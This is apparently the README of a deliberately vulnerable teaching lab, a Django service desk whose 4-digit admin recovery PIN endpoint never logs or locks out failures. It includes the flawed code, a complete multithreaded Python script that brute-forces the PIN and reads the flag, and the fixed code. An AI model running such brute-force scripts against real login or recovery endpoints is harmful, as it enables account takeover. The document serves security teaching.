# 安全日志与警报失效：恢复 PIN 失败尝试不记录（Python · Django · Gunicorn）

> CNS-A《信息安全管理》课程设计 A 题 · 靶场场景 14（`logging-python-django`）
> OWASP Top 10:2025 **A09 安全日志与警报失效** · CWE-778（日志记录不充分） / CWE-307（未限制认证尝试次数）
> 技术栈：Python 3.12 / Django 5.2 LTS / Gunicorn 27 / WhiteNoise（无数据库，签名 Cookie 会话） · 难度 ★★ · 单容器 512 MB

---

## 一、场景概览

**AegisDesk 运维支持台** 是一个内部 IT 服务台演示站点：值班专员使用公开的演示账号 `agent` 登录后可以查看待办工单；管理员账号平时不可用，只有通过 **“管理员应急恢复”** 通道输入 4 位应急恢复 PIN 才能为当前浏览器签发管理员会话，进而进入管理员控制台读取当前实例的 Flag，并在“安全日志”页查看审计事件与告警。

恢复页面明确写着策略：“同一来源连续输错 5 次将临时锁定 15 分钟，并记录安全日志、触发安全告警”。代码里也确实实现了这套机制（`desk/security.py` 的 `record_failure()` / `is_locked()` / 告警与锁定），**但恢复接口 `api_recovery` 的失败分支直接 `return`，从来没有调用 `record_failure()`**——失败尝试既不写审计事件、不累计失败次数、不锁定来源，也不产生任何告警。审计埋点只覆盖“成功路径”（应急恢复成功、专员登录成功）。结果是：`/api/recovery` 变成一个可以无限次尝试的 4 位 PIN（0000–9999，仅 10^4 种）校验接口，攻击者用十几秒就能枚举出 PIN、拿到管理员会话并读取 Flag，而 `/audit/` 安全日志页显示“失败尝试 0 次、锁定来源 0 个、告警 0 条”。

| 项目 | 说明 |
|---|---|
| 应用名 | AegisDesk 运维支持台（AegisDesk Service Desk） |
| 端口 | 容器内 `8000`（compose 默认映射宿主 `8000`，可用 `HOST_PORT` 覆盖） |
| 演示账号 | `agent / aegis123456`（值班专员，可看工单；非管理员）；管理员无口令入口，只能走应急恢复 |
| 应急恢复 PIN | 4 位十进制数字（0000–9999），环境变量 `RECOVERY_PIN` 注入，开发默认 `7325` |
| 会话 | Django `signed_cookies` 会话后端，Cookie 名 `aegisdesk_session`（HttpOnly、SameSite=Lax、30 分钟） |
| 漏洞点 | `src/desk/views.py` → `api_recovery()`：PIN 校验失败分支直接返回，未调用 `security.record_failure(source)`（失败不记录、不累计、不锁定、不告警） |
| 攻击目标 | 并发枚举 `/api/recovery` 的 0000–9999 → 命中 PIN 获得管理员会话 Cookie → `GET /api/admin/flag` 读取 Flag → `POST /verify` 通过校验 |
| 界面风格 | 与场景 1–13 一致的浅色卡片式后台（米白底、暖橙主色 `#ea580c`、无框架原生 JS） |
| 难度 | ★★（medium；写一个并发枚举脚本即可，无需逆向或爆破管理员口令） |

### 界面风格

- 浅米白背景 `#f7f5f2` + 白色卡片 + 暖橙主色 `#ea580c`，与 `cmdi-go-gin` / `idor-java-spring` / `crypto-go-gin` / `auth-jwt-java-spring` 同一套视觉语言；
- 页面：支持台首页 `/`（专员登录 + 待办工单）、管理员应急恢复 `/recovery/`、管理员控制台 `/console/`（仅管理员）、安全日志与告警 `/audit/`（仅管理员）；
- 前端原生 JS 把所有服务端数据用 `textContent` 写入，不含 `innerHTML` 等 HTML 注入汇点；工单页数据来自 `/api/tickets`，控制台 Flag 来自 `/api/admin/flag`，均不直接内嵌在页面模板里。

![AegisDesk 运维支持台首页](docs/evidence/01-aegisdesk-service-desk.png)

---

## 二、交付物清单

```text
logging-python-django/
├── Dockerfile                     # python:3.12-slim；pip 重试安装、collectstatic、非 root 用户 aegisdesk（uid 10001）
├── docker-compose.yml             # 单服务 app，镜像 cns-range/logging-python-django:latest
├── docker/entrypoint.sh           # 以 uid 10001 写入 /app/flag（0400）、删除回退文件、unset FLAG、exec gunicorn
├── meta.json                      # 场景元数据（appService=app、appPort=8000、memoryLimit=512m、verifyPath=/verify）
├── flag.txt                       # 开发默认 flag（与 compose 默认值一致；生产由调度器注入）
├── .dockerignore / .gitignore
├── src/
│   ├── manage.py
│   ├── requirements.txt           # Django 5.2.20、gunicorn 27.0.1、whitenoise 6.12.0、asgiref、sqlparse
│   ├── aegisdesk/                 # Django 工程：settings.py（无 DATABASES、signed_cookies 会话）、urls.py、wsgi.py
│   └── desk/
│       ├── apps.py
│       ├── flag.py                # 读取 /app/flag；hmac.compare_digest 校验 /verify 候选值
│       ├── recovery.py            # 加载 RECOVERY_PIN（4 位数字）、规范化候选 PIN、恒定时间比较
│       ├── security.py            # 审计与告警：record_failure()/is_locked()/record_success()/snapshot()（★ 失败记录函数未被接入）
│       ├── views.py               # ★ 故意漏洞：api_recovery() 失败分支直接 return，未调用 record_failure()
│       ├── templates/desk/        # index.html、recovery.html、console.html、audit.html（服务端模板，自动转义）
│       └── static/desk/           # style.css、app.js、favicon.svg（WhiteNoise 提供 /static/desk/*）
├── scripts/smoke_test.py          # 端到端冒烟测试（仅 Python 标准库；含并发枚举 PIN 攻击链与 /audit/ 零记录断言）
└── docs/evidence/
    ├── 01-aegisdesk-service-desk.png  # Edge 无头浏览器实际渲染的首页
    ├── smoke-test-output.txt      # 49/49 全通过（默认 flag / 默认 PIN 7325）
    ├── custom-flag-smoke-test-output.txt  # 自定义 FLAG + 自定义 PIN 6157 实例 49/49 全通过
    ├── runtime-inspection.txt     # 非 root、/app/flag 权限、进程环境变量无 FLAG、日志无 flag、安全响应头
    └── verification-report.md     # 验证报告（构建、运行、攻击链、边界）
```

> 说明：`.dockerignore` 不打包 `docs/ scripts/ meta.json README.md` 与 `__pycache__`；场景不依赖数据库、Redis 或任何外部服务。

---

## 三、架构与启动流程

```text
浏览器 / 调度器
      │  HTTP :8000
      ▼
┌────────────────────────── app 容器（uid 10001, 512MB, pids 256, no-new-privileges）──────────────────────────┐
│  Gunicorn 27（默认 1 worker × 4 threads，gthread）+ Django 5.2 + WhiteNoise                                   │
│    MIDDLEWARE：Security → WhiteNoise → Session → Common → Csrf → XFrameOptions                              │
│    页面路由：                                                                                                │
│      GET  /            支持台首页（匿名：登录表单；已登录：待办工单）                                        │
│      GET  /recovery/   管理员应急恢复页（已是管理员则 302 → /console/）                                      │
│      GET  /console/    管理员控制台页面壳（非管理员 302 → /recovery/）                                       │
│      GET  /audit/      安全日志与告警页（非管理员 302 → /recovery/；服务端渲染 snapshot()）                  │
│    接口：                                                                                                    │
│      POST /api/login   /api/logout      GET /api/me   GET /api/tickets                                      │
│      POST /api/recovery（★ 漏洞点）     GET /api/admin/flag（仅管理员会话）                                  │
│      GET  /healthz     POST /verify                                                                          │
│                                                                                                              │
│  desk/security.py（进程内存态审计与告警）                                                                    │
│    _failures / _locked_until / _alerts / _events                                                            │
│    record_failure()：失败累计 → 5 次/10 分钟 → 锁定 15 分钟 + 高等级告警（⚠ 已实现但未被任何视图调用）        │
│    record_success()：成功事件（AGENT_LOGIN / RECOVERY_SUCCESS）写入 _events                                   │
│                                                                                                              │
│  启动时读取 /app/flag（0400，属主 10001）→ 仅保存在内存，只有管理员会话访问 /api/admin/flag 才会返回        │
└──────────────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

**启动顺序**：`docker/entrypoint.sh`（uid 10001）→ 读取 `FLAG` 环境变量（为空时回退镜像内 `/app/private/flag.txt`）→ 写入 `/app/flag`（`0400`）→ 删除 `/app/private/flag.txt` 并 `unset FLAG` → `exec gunicorn aegisdesk.wsgi:application --bind 0.0.0.0:8000 --workers ${GUNICORN_WORKERS:-1} --threads ${GUNICORN_THREADS:-4} …`。应用从 `/app/flag` 读取 Flag，Gunicorn 进程环境里没有 `FLAG`，日志中也不出现 Flag 值。

---

## 四、快速开始

```powershell
cd challenges\logging-python-django

# 构建并启动（默认宿主端口 8000；本次验证使用 18014）
docker compose -p log-test up -d --build

# 查看状态与日志
docker ps --filter name=log-test
docker logs log-test-app-1

# 浏览器访问
# http://127.0.0.1:8000       （演示账号 agent / aegis123456；管理员入口 /recovery/）

# 健康检查
curl.exe -s http://127.0.0.1:8000/healthz
# {"status": "UP", "app": "AegisDesk"}

# 一键冒烟测试（含并发枚举 PIN 攻击链，约 15–30 秒）
python scripts\smoke_test.py --base-url http://127.0.0.1:8000 --expected-flag "flag{dev_logging_python_django_2026}" --expected-pin 7325

# 停止并销毁实例
docker compose -p log-test down
```

不同宿主端口并行启动：

```powershell
$env:HOST_PORT='18014'; docker compose -p log-test up -d
```

### 4.1 注入自定义 Flag / 自定义恢复 PIN（调度器等价操作）

```powershell
# PowerShell
$env:FLAG='flag{qa_logging_custom_2026}'; $env:RECOVERY_PIN='6157'; $env:HOST_PORT='18024'
docker compose -p log-custom up -d
```

```bash
# Bash / Git Bash
FLAG='flag{qa_logging_custom_2026}' RECOVERY_PIN=6157 HOST_PORT=18024 docker compose -p log-custom up -d
```

`entrypoint.sh` 会把注入的 `FLAG` 写入 `/app/flag`；`RECOVERY_PIN` 由应用启动时读取并校验为 4 位数字。`/verify` 与管理接口随之使用新 Flag，枚举命中的 PIN 也随之变化（已实测，见 `docs/evidence/custom-flag-smoke-test-output.txt`）。

### 4.2 调度器对接要点

| 项 | 值 |
|---|---|
| 构建上下文 | 场景目录（`docker-compose.yml` 同级的 `Dockerfile`） |
| 服务名 / 端口 | `app` / `8000` |
| 注入方式 | 环境变量 `FLAG`（必注入）；`RECOVERY_PIN`（可选，4 位数字，默认 `7325`）；`DJANGO_SECRET_KEY`（可选）；`GUNICORN_WORKERS`/`GUNICORN_THREADS`（可选，默认 `1`/`4`） |
| 健康检查 | `GET /healthz` 返回 `{"status":"UP","app":"AegisDesk"}`（compose 用 `python -c urllib.request.urlopen(...)`） |
| 通关校验 | `POST /verify`，请求 `{"flag":"..."}`，响应 `{"passed":true|false}` |
| 资源 | `mem_limit: 512m`、`cpus: 1.0`、`pids_limit: 256`、`no-new-privileges`（与 `xxe-python-django` 一致，未设置 `cap_drop`） |

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | 支持台首页：匿名展示登录表单；已登录（专员或管理员会话）展示“待办工单”卡片 |
| GET | `/recovery/` | 管理员应急恢复页；已是管理员 → 302 `/console/` |
| GET | `/console/` | 管理员控制台页面壳；非管理员 → 302 `/recovery/` |
| GET | `/audit/` | 安全日志与告警页（服务端渲染）；非管理员 → 302 `/recovery/` |
| GET | `/static/desk/*` | WhiteNoise 提供 `style.css`、`app.js`、`favicon.svg` |
| POST | `/api/login` | `{"username","password"}` → 200 `{"ok":true,"agent":{"username","displayName"}}` 并下发会话 Cookie；错误 401；缺字段/非法 JSON 400 |
| POST | `/api/logout` | 清空会话 → `{"ok":true}` |
| GET | `/api/me` | `{"authenticated":bool,"agent":{...}\|null,"admin":bool}` |
| GET | `/api/tickets` | 需专员或管理员会话（否则 401）→ `{"tickets":[...4 条静态工单...]}`（不含 Flag） |
| POST | `/api/recovery` | `{"pin":"4 位数字"}` → 成功 200 `{"ok":true,"redirect":"/console/"}` 并签发管理员会话 Cookie；PIN 错误 200 `{"ok":false,"message":"恢复 PIN 不正确。"}`；格式非法 400；非 POST 405。**失败不写任何日志/告警/计数** |
| GET | `/api/admin/flag` | 仅管理员会话 → `{"flag":"flag{...}"}`；其它会话（含匿名、专员）403 `{"error":"仅管理员可访问管理控制台。"}` |
| GET | `/healthz` | `{"status":"UP","app":"AegisDesk"}` |
| POST | `/verify` | 通关校验，只返回 `{"passed":true|false}`，不回显期望值；非字符串/缺字段/空值/非法 JSON 一律 `passed:false`；非 POST 405 |

> 所有 JSON 接口的请求体上限为 4 KB（`/verify` 为 8 KB）；响应均带 `Cache-Control: no-store`。

### 5.1 专员登录与工单示例

```powershell
# 1) 值班专员登录（保存会话 Cookie）
curl.exe -s -c cookies.txt -X POST http://127.0.0.1:18014/api/login -H "Content-Type: application/json" -d '{\"username\":\"agent\",\"password\":\"aegis123456\"}'
# {"ok": true, "agent": {"username": "agent", "displayName": "值班专员 · 沈宁"}}

# 2) 查看当前身份与待办工单
curl.exe -s -b cookies.txt http://127.0.0.1:18014/api/me
curl.exe -s -b cookies.txt http://127.0.0.1:18014/api/tickets
# {"tickets": [{"id": "TK-2041", "title": "VPN 客户端拨号后无法访问内网共享盘", ...}, ...]}

# 3) 专员访问管理接口 → 403
curl.exe -s -b cookies.txt -o NUL -w "%{http_code}" http://127.0.0.1:18014/api/admin/flag
# 403
```

### 5.2 应急恢复接口示例

```text
POST /api/recovery {"pin":"12"}       → 400 {"ok":false,"message":"请输入 4 位数字恢复 PIN。"}
POST /api/recovery {"pin":"abcd"}     → 400 {"ok":false,"message":"请输入 4 位数字恢复 PIN。"}
POST /api/recovery {"pin":1234}       → 400 {"ok":false,"message":"请输入 4 位数字恢复 PIN。"}
POST /api/recovery {"pin":"0000"}     → 200 {"ok":false,"message":"恢复 PIN 不正确。"}    ← 失败：无日志、无计数、无锁定、无告警
POST /api/recovery {"pin":"<正确PIN>"} → 200 {"ok":true,"redirect":"/console/"} + Set-Cookie: aegisdesk_session=…
```

### 5.3 `/verify` 示例

```text
POST /verify {"flag":"flag{definitely_wrong}"}                       → {"passed":false}
POST /verify {"flag":"flag{dev_logging_python_django_2026}"}         → {"passed":true}
POST /verify {"flag":12345} / {} / 非法 JSON                         → {"passed":false}
```

---

## 六、漏洞说明

### 6.1 漏洞位置与成因

`src/desk/views.py` → `api_recovery()`：

```python
source = security.client_key(request)

# 策略上已接入锁定检查：但失败从未被记录，所以这里永远不会命中。
if security.is_locked(source):
    return _no_store(JsonResponse({"ok": False, "message": "尝试次数过多，请 15 分钟后再试。"}, status=429))

pin = payload.get("pin")
if normalize_candidate(pin) is None:
    return _no_store(JsonResponse({"ok": False, "message": "请输入 4 位数字恢复 PIN。"}, status=400))

if not verify_recovery_pin(pin):
    # ⚠ 漏洞点：失败分支在此直接 return —— 未调用 security.record_failure(source)，
    #   没有审计事件、没有告警、没有锁定。
    return _no_store(JsonResponse({"ok": False, "message": "恢复 PIN 不正确。"}))

# 只有成功路径才进入审计与告警体系（记录一条成功事件）。
security.record_success("RECOVERY_SUCCESS", "admin", "管理员应急恢复成功，签发管理员会话", source)
request.session["is_admin"] = True
```

`src/desk/security.py` 里 `record_failure()` 写得很完整：按来源把失败时间戳放进 10 分钟滑动窗口，累计 5 次就把来源加入 `_locked_until`（15 分钟）并向 `_alerts` 追加一条高等级告警，`is_locked()` / `snapshot()` 也都能正确读取这些状态——**唯独没有任何视图调用 `record_failure()`**，于是：

1. **失败尝试不写安全日志**（CWE-778）：`/audit/` 的审计事件表里只有成功事件（`AGENT_LOGIN`、`RECOVERY_SUCCESS`），看不到任何一次失败；
2. **失败不累计、不锁定**（CWE-307）：`is_locked(source)` 恒为 False，429 分支永远走不到，页面宣传的“连续输错 5 次锁定 15 分钟”从未生效；
3. **不产生告警**：`_alerts` 永远为空，`/audit/` 的“未处置告警”恒为 0；
4. **低熵凭据 + 无限次尝试**：恢复 PIN 只有 4 位十进制数字（10^4 种），没有限速、没有验证码、没有失败延迟，攻击者可以在本地十几秒内枚举完整个空间；而成功与失败响应都是 HTTP 200（仅 `ok` 字段不同），也没有 429 之类的反馈来打断枚举。

这与真实事件中的典型模式一致：系统“有审计模块、有告警策略”，但关键失败路径漏了埋点，导致入侵与暴力尝试“静默成功”。

### 6.2 为什么“正常防线”挡不住

| 防线 | 实现 | 对枚举 PIN 攻击是否有效 |
|---|---|---|
| 4 位 PIN 恒定时间比较 | `hmac.compare_digest` | 无效：恒定时间只防时序侧信道，不防枚举 |
| 非 4 位数字 / 非字符串输入拒绝（400） | `normalize_candidate()` | 无效：攻击者只发合法格式 |
| 失败 5 次 / 10 分钟 → 锁定 15 分钟 + 告警 | `security.record_failure()` / `is_locked()` | **完全无效**：失败分支没调用 `record_failure()`，`is_locked()` 恒 False |
| 管理员控制台、安全日志页的会话守卫 | `console_page` / `audit_page` / `api_admin_flag` 检查 `session["is_admin"]` | 有效：所以必须先拿到管理员会话（枚举 PIN 后即可） |
| 专员登录失败不区分原因、统一提示 | `api_login` 统一 401 | 与本攻击无关：攻击者不需要专员账号 |
| Flag 文件 0400、进程环境无 `FLAG`、日志不打印 Flag | entrypoint + `FlagService` 等价逻辑 | 有效：Flag 只能通过管理员接口读出，不能直接读文件或从环境拿 |
| 无数据库、签名 Cookie 会话、CSP 等安全响应头 | settings + Django | 与场景目标无关的加固，不改变“失败不记录”的事实 |

关键认知：**日志与告警不是“锦上添花”，而是限速/锁定/检测得以生效的前提**。当失败尝试不被记录时，哪怕代码里有锁定函数、页面上写着锁定策略，实际防线也是 0。

### 6.3 攻击链（与 `scripts/smoke_test.py` 一致）

1. `POST /api/recovery` 携带 `{"pin":"0000"}`…`{"pin":"9999"}`，多线程 + HTTP keep-alive 长连接并发枚举；
2. 失败响应统一为 `200 {"ok":false,"message":"恢复 PIN 不正确。"}`，没有 429、没有延迟、没有任何阻断；
3. 某个 PIN 返回 `200 {"ok":true,"redirect":"/console/"}` 并在响应头 `Set-Cookie: aegisdesk_session=…` 中签发管理员会话；
4. 带该 Cookie 请求 `GET /api/admin/flag` → 200 返回 `{"flag":"flag{...}"}`；
5. （可选验证漏洞表现）带该 Cookie 打开 `GET /audit/`：**失败尝试 0 次、锁定来源 0 个、未处置告警 0 条**，事件表只有成功记录（`RECOVERY_SUCCESS`）——此前数千次失败没有任何痕迹；
6. 把读到的 Flag 提交 `POST /verify` → `{"passed":true}`。

### 6.4 Flag 的暴露面

- Flag 只存在于 `/app/flag`（`0400`，属主 `uid 10001`）与应用进程内存；
- 进程环境中没有 `FLAG`（entrypoint 已 `unset`）；
- `/healthz`、`/`、`/recovery/`、`/static/**`、`/api/me`、`/api/tickets` 均不返回 Flag；
- 只有携带 `session["is_admin"] == True` 会话的 `GET /api/admin/flag` 才返回 Flag；匿名与专员会话返回 403。

---

## 七、攻击步骤（已实测）

### 7.1 脚本化通关（仅 Python 标准库，多线程 + keep-alive）

把下面保存为 `exploit.py`，在任意目录运行 `python exploit.py http://127.0.0.1:18014`（默认 8000 端口可省略参数）：

```python
import concurrent.futures, http.client, json, sys, threading

base = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000"
host, port = base.replace("http://", "").rstrip("/").split(":")
port = int(port)
stop = threading.Event()
result = {"pin": None, "cookie": ""}

def new_conn():
    return http.client.HTTPConnection(host, port, timeout=10)

def worker(pins):
    conn = new_conn()
    try:
        for pin in pins:
            if stop.is_set():
                return
            data = {}
            for _ in range(3):
                try:
                    conn.request("POST", "/api/recovery", body=json.dumps({"pin": pin}).encode(),
                                 headers={"Content-Type": "application/json"})
                    resp = conn.getresponse()
                    data = json.loads(resp.read().decode())
                    break
                except Exception:                       # 服务端 keep-alive 超时断连 → 重连重发
                    conn.close()
                    conn = new_conn()
            if data.get("ok"):
                result["pin"] = pin
                result["cookie"] = resp.getheader("Set-Cookie", "").split(";", 1)[0]
                stop.set()
                return
    finally:
        conn.close()

pins = [f"{i:04d}" for i in range(10000)]
step = (len(pins) + 11) // 12
with concurrent.futures.ThreadPoolExecutor(max_workers=12) as pool:
    pool.map(worker, [pins[i:i + step] for i in range(0, len(pins), step)])
print("PIN =", result["pin"])

r = new_conn()
r.request("GET", "/api/admin/flag", headers={"Cookie": result["cookie"]})
flag = json.loads(r.getresponse().read().decode())["flag"]
print("GET /api/admin/flag =>", flag)
r.request("POST", "/verify", body=json.dumps({"flag": flag}).encode(), headers={"Content-Type": "application/json"})
print("/verify =>", r.getresponse().read().decode())
```

实测输出（默认 PIN `7325` 的实例，约 30 秒；冒烟测试里的同款并发逻辑约 12–30 秒）：

```text
PIN = 7325
GET /api/admin/flag => flag{dev_logging_python_django_2026}
/verify => {"passed": true}
```

> 冒烟测试版本的枚举结果：默认 PIN `7325` 用了 7844 次尝试命中；自定义 PIN `6157` 用了 3833 次尝试命中——全程没有出现 429、没有锁定、`/audit/` 也没有留下任何失败记录。

### 7.2 浏览器手动通关

1. 打开 `http://127.0.0.1:18014`，可用 `agent / aegis123456` 登录看工单，但右上角没有管理员入口；点击导航“应急恢复”或直接访问 `/recovery/`；
2. 页面提示“同一来源连续输错 5 次将临时锁定 15 分钟，并记录安全日志、触发安全告警”——随便输错一个 PIN（例如 `0000`）→ 提示“恢复 PIN 不正确。”；再连续输错 6 次以上，依然每次都直接返回“恢复 PIN 不正确。”，**不会被锁定**（说明失败没有被计数）；
3. 用 7.1 的脚本（或 Burp Intruder 对 `POST /api/recovery` 的 `pin` 字段做 0000–9999 的 Cluster bomb / Pitchfork 枚举，并发 12 以上）找出返回 `{"ok":true}` 的那个 PIN；
4. 在浏览器里访问 `/recovery/` 输入该 PIN → 自动跳转到 `/console/` → “实例 Flag”卡片显示 `flag{...}`；
5. 点击右上角“安全日志”（`/audit/`）→ 可以看到“恢复 PIN 失败尝试 0 次 / 锁定中的来源 0 / 未处置告警 0”、告警为空、审计事件里只有 `RECOVERY_SUCCESS` 一条成功记录——刚才数千次失败没有任何痕迹；
6. 把 Flag 提交到平台的 Flag 校验入口（后端转发到实例 `POST /verify`）。

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18014 --expected-flag "flag{dev_logging_python_django_2026}" --expected-pin 7325
```

覆盖 49 项检查：健康检查、首页/应急恢复页/静态资源约束（无题面/Hint/Flag、`app.js` 仅 `textContent` 无 HTML 注入汇点）、未登录拦截（302/401/403）、专员登录/工单/非管理员跳转、`/api/recovery` 输入校验（405/400/非字符串/位数错误/错误 PIN 统一文案）、**并发枚举 0000–9999 命中 PIN 并捕获管理员会话 Cookie**、管理员控制台与 `/api/admin/flag`、**攻击后 `/audit/` 仍显示 0 失败 / 0 锁定 / 0 告警、无失败事件、只有成功事件**、`/verify` 负例与正例（读到 Flag 与期望注入值一致）、Flag 文件不可经 HTTP 读取。实测结果 `49/49 checks passed, 0 failed`（`docs/evidence/smoke-test-output.txt`）。

---

## 八、修复对照

### 8.1 接入失败审计（文档对照，不应用到当前漏洞版）

```python
# 修复方式：失败分支在返回前调用 record_failure(source) —— 失败要计数、要锁定、要写日志、要告警；
# 同时给恢复接口加服务端限速（如每来源 10 分钟最多 5 次），并把恢复 PIN 提升到足够熵。
@csrf_exempt
def api_recovery_fixed(request):
    if request.method != "POST":
        return _no_store(JsonResponse({"ok": False, "message": "仅支持 POST 请求。"}, status=405))
    payload = _parse_json_body(request)
    if payload is None:
        return _no_store(JsonResponse({"ok": False, "message": "请求格式不正确。"}, status=400))

    source = security.client_key(request)
    if security.is_locked(source):
        return _no_store(JsonResponse({"ok": False, "message": "尝试次数过多，请稍后再试。"}, status=429))

    pin = payload.get("pin")
    if normalize_candidate(pin) is None:
        security.record_failure(source, note="恢复 PIN 格式非法")
        return _no_store(JsonResponse({"ok": False, "message": "请输入恢复 PIN。"}, status=400))

    if not verify_recovery_pin(pin):
        # ★ 修复点：失败必须先记账——计数 + 锁定 + 告警 + 写入安全日志/集中式日志（含 source、时间、结果）
        alerted = security.record_failure(source, note="恢复 PIN 校验失败")
        security.record_audit("RECOVERY_FAILURE", "unknown", "恢复 PIN 校验失败", source)
        if alerted:
            # 真实系统应推送到 SIEM / 告警通道（邮件、IM、工单），而不是只留在内存
            audit_logger.warning("recovery pin brute-force suspected from %s", source)
        return _no_store(JsonResponse({"ok": False, "message": "恢复 PIN 不正确。"}))

    security.record_success("RECOVERY_SUCCESS", "admin", "管理员应急恢复成功，签发管理员会话", source)
    request.session["is_admin"] = True
    request.session["admin_name"] = "admin"
    return _no_store(JsonResponse({"ok": True, "redirect": "/console/"}))
```

配套要求：

- **失败路径必须与成功路径同等埋点**：任何认证/授权/恢复/校验接口，在失败 `return` 之前统一调用审计函数（最好用统一装饰器/中间件，避免逐分支漏写）；
- **审计日志外置且只追加**：写入集中式日志系统（文件 + 轮转、syslog、SIEM、数据库审计表），不要只放在进程内存里；记录时间、来源 IP、账号/入口、动作、结果、请求 ID；日志本身要防篡改并设置保留期；
- **告警要落地**：达到阈值（如 5 分钟内 5 次失败、或任意一次恢复失败）即触发实时告警，并有值班响应流程；
- **限速与锁定在服务端强制执行**：按来源 + 全局双维度滑动窗口/令牌桶，命中后返回 429 并记录；分布式部署时用共享存储（Redis/DB）替代进程内存；
- **提高凭据熵**：应急恢复不应使用 4 位 PIN；至少 128 bit 随机的一次性恢复码，离线保管、用后即废、绑定工单审批；
- **最小权限**：恢复成功事件本身也应是高优先级告警（非工作时间的恢复操作尤其可疑），并通知管理员；
- **回归测试**：把“攻击后审计计数应为 N、出现告警、来源被锁定（429）”写进自动化测试。

### 8.2 修复后的回归验证建议

| 用例 | 期望 |
|---|---|
| 连续 5 次错误 PIN | 每次返回 200 ok=false，但 `/audit/` 失败计数 +5，第 5 次后出现高等级告警 |
| 第 6 次请求 | 返回 429（锁定 15 分钟），并新增一条锁定告警 |
| 攻击脚本枚举 0000–9999 | 最多尝试 5 次即被 429 阻断，无法命中 PIN |
| 错误格式（`12`、`abcd`、`1234`） | 同样计入失败并写审计 |
| 成功恢复 | 写入 `RECOVERY_SUCCESS` 事件并触发“管理员恢复”通知 |
| 审计页 | 失败统计、锁定来源数、告警数与实际攻击次数一致；事件表包含失败与成功两类记录 |
| 进程重启 | 审计事件与告警不丢失（已落到外部存储） |

---

## 九、验证记录

| 验证项 | 结果 | 证据 |
|---|---|---|
| 镜像构建（`docker build -t cns-range/logging-python-django:latest .`） | 成功（`python:3.12-slim`，pip 安装 Django 5.2.20 / gunicorn 27.0.1 / whitenoise 6.12.0，`collectstatic` 复制 3 个静态文件） | 本次构建日志 |
| 容器启动 / 健康检查 | `GET /healthz` → `{"status": "UP", "app": "AegisDesk"}`，compose healthcheck 通过 | `docs/evidence/smoke-test-output.txt` |
| 端到端冒烟测试（默认 Flag + 默认 PIN `7325`） | **49/49 通过**，`exit=0` | `docs/evidence/smoke-test-output.txt` |
| 默认 Flag 攻击链 | 枚举 7844 次命中 PIN `7325` → 捕获管理员 Cookie → `GET /api/admin/flag` 返回 `flag{dev_logging_python_django_2026}` → `/verify passed=true` | 同上 |
| 攻击后审计页 | 失败尝试 `0`、锁定来源 `0`、未处置告警 `0`、无失败事件、仅有 `RECOVERY_SUCCESS` 成功事件 | 同上 |
| 自定义 Flag + 自定义 PIN（`flag{qa_logging_custom_2026}`、`RECOVERY_PIN=6157`、`HOST_PORT=18024`） | **49/49 通过**，3833 次命中 `6157`，读到并校验通过自定义 Flag | `docs/evidence/custom-flag-smoke-test-output.txt` |
| 运行身份与权限 | `uid=10001(aegisdesk)`；`/app/flag` 为 `-r-------- 10001:10001`（36 字节）；`/app/private` 为 `drwx------` 且 `flag.txt` 已被删除；进程环境无 `FLAG`（仍有 `RECOVERY_PIN`、`DJANGO_SECRET_KEY` 等配置变量）；`User=10001:10001`、`Memory=536870912`、`PidsLimit=256`、`SecurityOpt=[no-new-privileges:true]` | `docs/evidence/runtime-inspection.txt` |
| 日志保密 | 容器日志中出现 `flag{` 的次数为 0 | `docs/evidence/runtime-inspection.txt` |
| 安全响应头 | `/` 返回 `X-Frame-Options: DENY`、`X-Content-Type-Options: nosniff`、`Referrer-Policy: same-origin`、`Cross-Origin-Opener-Policy: same-origin`、`Cache-Control: no-store`、`Vary: Cookie` | `docs/evidence/runtime-inspection.txt` |

---

## 十、边界说明与注意事项

1. **仅限隔离教学环境**：本应用故意保留“失败尝试不记录、不锁定、不告警”的漏洞，禁止部署到公网或任何真实业务环境；实例使用 `no-new-privileges`、非 root（uid 10001）、512 MB 内存与 256 进程上限，仅本机回环/调度器内网可达。
2. **不做与本场景无关的加固**：没有加入验证码、登录限速、HTTPS/HSTS（避免把目标漏洞淹没在无关防护里）；`/verify` 与管理接口仍做了恒定时间比较与不回显期望值。
3. **恢复 PIN 是低熵演示凭据**：4 位 PIN（默认 `7325`）是本场景为了“可枚举”而刻意设计的，生产调度器可通过 `RECOVERY_PIN` 为每个实例注入不同值，但**长度仍是 4 位**——这是漏洞的一部分，不是配置错误。`RECOVERY_PIN`、`DJANGO_SECRET_KEY` 是普通配置变量，不是 Flag；Flag 仅存在于 `/app/flag` 且已从进程环境 `unset`。
4. **审计状态保存在进程内存**：`desk/security.py` 的 `_events` / `_failures` / `_alerts` 在各 Gunicorn worker 间不共享，因此 compose 默认 `GUNICORN_WORKERS=1`、`GUNICORN_THREADS=4`（gthread），保证 `/audit/` 视图一致；若把 worker 调大，成功事件可能在另一个 worker 里看不到（失败本来就没记录，不受影响）。生产环境应使用集中式日志/SIEM 而不是进程内存。
5. **重复运行冒烟测试前建议重建实例**：攻击成功后会向内存 `_events` 追加 `RECOVERY_SUCCESS` 事件、并把当前来源记为已恢复；同一实例多次运行冒烟仍能通过（`/audit/` 的 0 失败/0 告警断言不受成功事件影响），但 `docker compose -p log-test down && docker compose -p log-test up -d` 可得到干净的初始状态。
6. **枚举脚本使用 HTTP keep-alive**：本地 Windows 回环上每次新建 TCP 连接约 40 ms（Nagle + 延迟 ACK），上万次短连接既慢又可能耗尽临时端口；`scripts/smoke_test.py` 与 7.1 的参考脚本都让每个线程复用一条长连接（12 条连接），实测 3833–7844 次枚举在 12–30 秒内完成。
